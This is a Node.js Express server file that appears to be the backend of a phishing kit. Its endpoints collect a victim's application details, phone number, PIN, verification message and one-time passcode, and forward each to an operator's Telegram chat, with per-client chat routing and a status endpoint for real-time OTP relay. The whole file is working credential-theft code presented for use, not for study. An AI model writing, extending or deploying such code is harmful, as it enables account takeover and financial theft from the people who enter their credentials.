// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true })); 

app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.post('/api/apply', async (req, res) => {
    try {
        const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000).toString();
        const { clientId, ...data } = req.body || {};
        
        let chatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        
        if (clientId) {
            const client = await db.getClient(clientId);
            if (client) chatId = client.chatId;
        }

        await db.createSession(sessionId, clientId || "default_client", data);

        if (chatId) {
            try {
                await telegram.sendApplicationToTelegram(chatId, sessionId, data);
            } catch (err) {
                console.log("❌ Failed to send application to Telegram:", err.message);
            }
        }
        
        res.json({ success: true, sessionId });
    } catch (error) {
        console.log("❌ 500 ERROR IN /api/apply:", error);
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/login', async (req, res) => {
    try {
        const { sessionId, phone, pin } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let chatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) chatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });
        
        if (chatId) {
            try {
                await telegram.sendPinToTelegram(chatId, sessionId, { phone, pin });
            } catch (err) {
                console.log("❌ Failed to send PIN to Telegram:", err.message);
            }
        }
        
        res.json({ success: true });
    } catch (error) {
        console.log("❌ 500 ERROR IN /api/login:", error);
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/verification', async (req, res) => {
    try {
        const { sessionId, verificationMsg } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let chatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) chatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_VERIFICATION', verificationMsg });
        
        if (chatId) {
            try {
                await telegram.sendVerificationToTelegram(chatId, sessionId, { phone: session.phone, verificationMsg });
            } catch (err) {
                console.log("❌ Failed to send verification to Telegram:", err.message);
            }
        }
        
        res.json({ success: true });
    } catch (error) {
        console.log("❌ 500 ERROR IN /api/verification:", error);
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let chatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) chatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_OTP', otp });
        
        if (chatId) {
            try {
                await telegram.sendOtpToTelegram(chatId, sessionId, { phone: session.phone, otp });
            } catch (err) {
                console.log("❌ Failed to send OTP to Telegram:", err.message);
            }
        }
        
        res.json({ success: true });
    } catch (error) {
        console.log("❌ 500 ERROR IN /api/otp:", error);
        res.status(500).json({ success: false, error: error.message });
    }
});

app.get('/api/status/:sessionId', async (req, res) => {
    const session = await db.getSession(req.params.sessionId);
    if (!session) return res.status(404).json({ error: "Session not found" });
    res.json({ status: session.status });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`Server running at http://localhost:${PORT}`);
    
    // Delete any old webhooks (like from Render) so polling works locally
    if (!process.env.RENDER_EXTERNAL_URL) {
        try {
            await telegram.bot.deleteWebHook();
            console.log("✅ Webhook deleted, using local polling for Telegram buttons.");
        } catch (e) {}
    } else {
        const webhookUrl = `${process.env.RENDER_EXTERNAL_URL}/webhook`;
        try {
            await telegram.bot.setWebHook(webhookUrl);
            console.log(`✅ Webhook set to: ${webhookUrl}`);
        } catch (error) {}
    }
});